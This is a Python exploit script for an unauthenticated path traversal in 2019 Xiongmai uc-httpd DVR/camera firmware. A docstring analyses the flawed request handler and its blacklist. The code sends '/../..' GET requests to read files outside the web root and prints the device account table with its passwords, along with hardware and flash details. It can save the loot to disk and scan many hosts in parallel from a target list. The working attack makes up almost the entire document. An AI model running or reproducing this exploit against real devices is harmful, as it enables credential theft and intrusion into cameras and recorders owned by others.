#!/usr/bin/env python3
"""
Xiongmai uc-httpd (2019 "Sofia" build) - unauthenticated path traversal recon

Reads files outside the web root and reconstructs the device profile: hardware
model, firmware, board layout, flash geometry, and the account table.

    python poc_traversal_recon.py 1.2.3.4
    python poc_traversal_recon.py 1.2.3.4:8080 --info
    python poc_traversal_recon.py 1.2.3.4 --dump ./loot
    python poc_traversal_recon.py 1.2.3.4 --path /mnt/custom/ProductDefinition
    python poc_traversal_recon.py --list targets.txt --workers 16

    python poc_traversal_recon.py --check 1.2.3.4      # blacklist sanity

============================== THE VULNERABILITY =============================

Handler:  sub_52ED5C  @ 0x52ED5C   (web request dispatcher)
Build:    Sofia, Feb 26 2019, ARM32 ELF

    v54 = <path from the request line, query stripped>
    if (strstr(v54, "/mtd/") || strstr(v54, "/dev/") || strstr(v54, "/var/")
     || strstr(v54, "/Config/") || strstr(v54, "/sbin/") || strstr(v54, "/proc/")
     || strstr(v54, "/tmp/") || strstr(v54, "/etc/") || strstr(v54, "bin"))
    {
        printf("ParseAndHandReq 1121 not support dir:%s\\n", v54);
        /* falls through with `s` unwritten -> stat() fails -> 404 */
    }
    else
    {
        if (strstr(v54, "logo/")) v67 = "/mnt";       /* root switch */
        else                      v67 = "/mnt/web";   /* normal root */
        snprintf(s, 0x7F, "%s/%s", v67, v54);
    }
    stat(s, &st);
    fopen(s, "r");                                    /* serve */

There is no canonicalisation anywhere in the binary: `realpath`, chroot and
`canonicalize` all return zero hits across 10.3 MB. `..` is never rejected.

The only defence is a nine-entry substring blacklist, and it does not include
`/mnt/`, which is where every interesting file lives:

    /mnt/custom/Account.custom      account table, NoMD5 plaintext-ish values
    /mnt/custom/ProductDefinition   hardware model, logo flash window
    /mnt/custom/CustomConfig/hardware   board -> decoder chip map
    /mnt/custom/hwid.conf           hardware id
    /mnt/web/*                      the web root itself, incl. 117 KB index

`/mnt/mtd/Config/Account1` (the live account DB) is blocked by `/mtd/` and
`/Config/`, and the filesystem was measured case-sensitive, so it stays out of
reach. Everything under /mnt/custom does not.

=============================== WHY IT MATTERS ==============================

ProductDefinition leaks the exact flash window for the logo partition
(`Begin`/`End` addresses) and the pack size, which pairs with the upgrade path.
CustomConfig/hardware enumerates every mainboard this firmware supports and the
decoder each one carries. Account.custom carries the account table with
`NoMD5` flags telling you whether a stored value is hashed or raw.

Confirmed readable, unauthenticated, on live devices:
    /mnt/custom/Account.custom                  2007 bytes
    /mnt/custom/ProductDefinition                258 bytes
    /mnt/custom/CustomConfig/hardware            644 bytes
    /mnt/custom/Player/MediaPlayerCodec.exe   400872 bytes (PE)
    /mnt/web / index.htm                      117785 bytes

Authorized testing only.
"""

import argparse
import json
import os
import re
import socket
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

DEFAULT_TIMEOUT = 10.0
USER_AGENT = "Mozilla/5.0"

# The nine substrings sub_52ED5C rejects. Anything containing one of these is
# never served, so the tool filters locally and tells you why.
BLACKLIST = ("/mtd/", "/dev/", "/var/", "/Config/", "/sbin/",
             "/proc/", "/tmp/", "/etc/", "bin")

# Paths the binary itself references, under /mnt/custom and /mnt/web only.
# These all pass the blacklist.
TARGETS = (
    # --- highest value: device identity and flash geometry ---
    "/mnt/custom/ProductDefinition",
    "/mnt/custom/Account.custom",
    "/mnt/custom/CustomConfig/hardware",
    "/mnt/custom/CustomConfig/BuildDate.custom",
    "/mnt/custom/hwid.conf",
    # --- supporting files ---
    "/mnt/custom/FlagUseOldSN",
    "/mnt/custom/WeakTipInternet.flag",
    "/mnt/custom/showDefaultUser",
    "/mnt/custom/Player/MediaPlayerCodec.exe",
    "/mnt/custom/data/Fonts/gbkpy.mb",
    "/mnt/custom/data/Strings/SimpChinese",
    "/mnt/web",
    "/mnt/web/Login.htm",
    "/mnt/web/index.htm",
    "/mnt/web/DVR.htm",
    "/mnt/web/mt.js",
)

NOTFOUND = b"404 File Not Found"
TRAVERSAL_PREFIX = "/../.."


def split_target(t):
    t = t.strip()
    if "://" in t:
        t = t.split("://", 1)[1]
    t = t.rstrip("/")
    if ":" in t:
        host, _, port = t.rpartition(":")
        try:
            return host, int(port)
        except ValueError:
            return t, 80
    return t, 80


def blocked_by(path):
    """Return the blacklist token that would block this path, or None."""
    for token in BLACKLIST:
        if token in path:
            return token
    return None


def http_get(host, port, url_path, timeout=DEFAULT_TIMEOUT):
    req = ("GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: %s\r\n"
           "Connection: close\r\n\r\n" % (url_path, host, USER_AGENT)).encode()
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
    except OSError as exc:
        return None, str(exc)
    sock.settimeout(timeout)
    buf = b""
    try:
        sock.sendall(req)
        while len(buf) < 2_000_000:
            chunk = sock.recv(65536)
            if not chunk:
                break
            buf += chunk
        return buf, None
    except Exception as exc:
        return None, str(exc)
    finally:
        try:
            sock.close()
        except OSError:
            pass


def fetch_file(host, port, fs_path, timeout=DEFAULT_TIMEOUT):
    """Read `fs_path` (an absolute device path) through the traversal."""
    token = blocked_by(fs_path)
    if token:
        return {"path": fs_path, "status": "blocked", "token": token}

    url = TRAVERSAL_PREFIX + fs_path
    reply, err = http_get(host, port, url, timeout)
    if err:
        return {"path": fs_path, "status": "error", "error": err}

    head, _, body = reply.partition(b"\r\n\r\n")
    status_line = head.split(b"\r\n", 1)[0].decode("latin-1", "replace")

    if NOTFOUND in body:
        return {"path": fs_path, "status": "missing", "http": status_line}
    if not body:
        return {"path": fs_path, "status": "empty", "http": status_line}
    return {"path": fs_path, "status": "ok", "http": status_line,
            "len": len(body), "body": body}


# ---------------------------------------------------------------- parsers

def parse_product_definition(body):
    """ProductDefinition is a small JSON object."""
    try:
        d = json.loads(body.decode("utf-8", "replace").strip())
    except ValueError:
        return None
    out = {}
    for k in ("Hardware", "Vendor", "CompatibleVersion", "LogoPartType",
              "PackSize", "PreRecSize", "UpdataTime", "UpdataType"):
        if k in d:
            out[k] = d[k]
    logo = d.get("LogoArea")
    if isinstance(logo, dict):
        out["LogoArea_Begin"] = logo.get("Begin")
        out["LogoArea_End"] = logo.get("End")
        try:
            b = int(str(logo.get("Begin", "0")), 16)
            e = int(str(logo.get("End", "0")), 16)
            out["LogoArea_Size"] = e - b
        except ValueError:
            pass
    return out or None


def parse_accounts(body):
    """Account.custom is a JSON object with Groups and Users."""
    try:
        d = json.loads(body.decode("utf-8", "replace").strip())
    except ValueError:
        return None

    users = []
    for u in d.get("Users", []):
        users.append({
            "name": u.get("Name", ""),
            "group": u.get("Group", ""),
            "password": u.get("Password", ""),
            "no_md5": u.get("NoMD5"),
            "reserved": u.get("Reserved"),
            "sharable": u.get("Sharable"),
            "memo": u.get("Memo", ""),
        })
    groups = [g.get("Name", "") for g in d.get("Groups", [])]
    return {"users": users, "groups": groups,
            "last_login": d.get("lastLogin")}


def parse_hardware_table(body):
    """CustomConfig/hardware is a brace-delimited board map, not JSON."""
    text = body.decode("latin-1", "replace")
    boards = []
    current = None
    for line in text.splitlines():
        s = line.strip()
        m = re.match(r"hardware:([A-Za-z0-9_\-]+)", s)
        if m:
            current = {"board": m.group(1), "adtype": None}
            boards.append(current)
            continue
        m = re.match(r"ADTYPE:([A-Za-z0-9_\-]+)", s)
        if m and current is not None:
            current["adtype"] = m.group(1)
    return boards or None


def js_var(text, name):
    m = re.search(r'var\s+%s\s*=\s*"([^"]*)"' % re.escape(name), text)
    return m.group(1) if m else None


# ---------------------------------------------------------------- reporting

def print_info(host, port, results):
    by_path = {r["path"]: r for r in results}

    print()
    print("=" * 70)
    print("  %s:%d" % (host, port))
    print("=" * 70)

    prod = by_path.get("/mnt/custom/ProductDefinition")
    if prod and prod["status"] == "ok":
        info = parse_product_definition(prod["body"])
        if info:
            print("  device")
            print("    hardware      : %s" % info.get("Hardware", "?"))
            print("    vendor        : %s" % info.get("Vendor", "?"))
            print("    build         : %s" % info.get("UpdataTime", "?"))
            print("    logo flash    : %s - %s (%s bytes)"
                  % (info.get("LogoArea_Begin"), info.get("LogoArea_End"),
                     info.get("LogoArea_Size")))
            print("    pack size     : %s" % info.get("PackSize"))
            print("    logo type     : %s" % info.get("LogoPartType"))
        else:
            print("  device        : ProductDefinition unparsable")
    else:
        print("  device        : ProductDefinition not served (%s)"
              % (prod["status"] if prod else "not requested"))

    acct = by_path.get("/mnt/custom/Account.custom")
    if acct and acct["status"] == "ok":
        parsed = parse_accounts(acct["body"])
        if parsed:
            print()
            print("  accounts")
            for u in parsed["users"]:
                flags = []
                if u["no_md5"]:
                    flags.append("NoMD5")
                if u["reserved"]:
                    flags.append("reserved")
                print("    %-12s pw=%-16s group=%-6s %s"
                      % (u["name"], u["password"], u["group"],
                         " ".join(flags)))
            if parsed["last_login"]:
                print("    last login    : %s" % parsed["last_login"])
            print("    groups        : %s" % ", ".join(parsed["groups"]))
        else:
            print("  accounts      : Account.custom unparsable")
    else:
        print("  accounts      : Account.custom not served (%s)"
              % (acct["status"] if acct else "not requested"))

    hw = by_path.get("/mnt/custom/CustomConfig/hardware")
    if hw and hw["status"] == "ok":
        boards = parse_hardware_table(hw["body"])
        if boards:
            print()
            print("  supported boards (%d)" % len(boards))
            for b in boards[:12]:
                print("    %-22s adtype=%s" % (b["board"], b["adtype"] or "?"))
            if len(boards) > 12:
                print("    ... %d more" % (len(boards) - 12))

    web = by_path.get("/mnt/web")
    if web and web["status"] == "ok":
        text = web["body"].decode("latin-1", "replace")
        ver = js_var(text, "g_SoftWareVersion")
        serial = js_var(text, "g_SerialNo")
        hwv = js_var(text, "g_HardWareVersion")
        if ver or serial or hwv:
            print()
            print("  web root variables")
            if ver:
                print("    firmware      : %s" % ver)
            if hwv:
                print("    hardware ver  : %s" % hwv)
            if serial:
                print("    serial        : %s" % serial)

    readable = [r for r in results if r["status"] == "ok"]
    print()
    print("  served files (%d)" % len(readable))
    for r in sorted(readable, key=lambda x: -x["len"]):
        print("    %8d  %s" % (r["len"], r["path"]))
    print()


def dump_files(results, outdir):
    os.makedirs(outdir, exist_ok=True)
    n = 0
    for r in results:
        if r["status"] != "ok":
            continue
        safe = r["path"].strip("/").replace("/", "_")
        path = os.path.join(outdir, safe)
        with open(path, "wb") as fh:
            fh.write(r["body"])
        n += 1
    print("[*] wrote %d file(s) to %s" % (n, outdir))


# ---------------------------------------------------------------- driver

def run(host, port, targets, timeout=DEFAULT_TIMEOUT):
    results = []
    for path in targets:
        results.append(fetch_file(host, port, path, timeout))
    return results


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description="Xiongmai 2019 unauthenticated path traversal recon")
    ap.add_argument("target", nargs="?", help="ip or ip:port")
    ap.add_argument("--list", dest="target_list",
                    help="file of targets, one per line")
    ap.add_argument("--workers", type=int, default=8)
    ap.add_argument("--path", action="append", default=None,
                    help="read a single absolute device path (repeatable)")
    ap.add_argument("--info", action="store_true",
                    help="pretty-print the device profile (default)")
    ap.add_argument("--dump", metavar="DIR",
                    help="save every readable file to DIR")
    ap.add_argument("--check", action="store_true",
                    help="verify the traversal primitive and blacklist behaviour")
    ap.add_argument("--json", action="store_true", help="machine-readable output")
    ap.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT)
    args = ap.parse_args(argv)

    targets = []
    if args.target_list:
        with open(args.target_list, encoding="utf-8") as fh:
            targets += [ln.strip() for ln in fh
                        if ln.strip() and not ln.startswith("#")]
    if args.target:
        targets.append(args.target)
    if not targets:
        ap.error("give a target or --list")

    scan_targets = args.path if args.path else list(TARGETS)

    # ---- blacklist sanity check -------------------------------------
    if args.check:
        print("[*] blacklist verification (sub_52ED5C gates on these)")
        for p in scan_targets:
            tok = blocked_by(p)
            if tok:
                print("    BLOCKED by %-10r  %s" % (tok, p))
            else:
                print("    servable            %s" % p)
        print()
        print("[*] the primitive: GET %s<path>" % TRAVERSAL_PREFIX)
        print("    no realpath/chroot/canonicalize in the binary; '..' unfiltered")
        return 0

    # ---- multi-target ------------------------------------------------
    if len(targets) > 1:
        def one(t):
            h, p = split_target(t)
            return t, run(h, p, scan_targets, args.timeout)

        all_results = {}
        with ThreadPoolExecutor(max_workers=args.workers) as pool:
            futs = {pool.submit(one, t): t for t in targets}
            for f in as_completed(futs):
                try:
                    name, res = f.result()
                except Exception as exc:
                    all_results[futs[f]] = []
                    print("[!] %s: %s" % (futs[f], exc))
                    continue
                all_results[name] = res

        if args.json:
            out = {}
            for name, res in all_results.items():
                out[name] = [
                    {k: v for k, v in r.items() if k != "body"}
                    for r in res
                ]
            print(json.dumps(out, indent=2))
            return 0

        vuln = 0
        for name in targets:
            res = all_results.get(name, [])
            ok = [r for r in res if r["status"] == "ok"]
            if ok:
                vuln += 1
                h, p = split_target(name)
                print_info(h, p, res)
        print("=" * 70)
        print("  %d/%d hosts served files through the traversal" %
              (vuln, len(targets)))
        print("=" * 70)
        return 0

    # ---- single target -----------------------------------------------
    host, port = split_target(targets[0])
    print("[*] %s:%d -- %d path(s)" % (host, port, len(scan_targets)))
    results = run(host, port, scan_targets, args.timeout)

    if args.json:
        print(json.dumps([
            {k: v for k, v in r.items() if k != "body"} for r in results
        ], indent=2))
    else:
        print_info(host, port, results)

    if args.dump:
        dump_files(results, args.dump)

    readable = sum(1 for r in results if r["status"] == "ok")
    return 0 if readable else 1


if __name__ == "__main__":
    raise SystemExit(main())
